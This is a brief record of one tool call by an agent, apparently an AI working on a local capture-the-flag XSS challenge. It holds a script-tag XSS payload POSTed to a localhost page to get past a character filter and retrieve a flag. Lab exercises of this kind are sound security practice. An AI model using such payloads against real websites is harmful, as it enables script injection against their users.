# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when response contains flag or XSS payload executes without 'a' character filter blocking","directly_call_identifier":"page_xss_filter_bypass_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"name=\u003cscript\u003eprompt('XSS')\u003c/script\u003e","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"}}
```

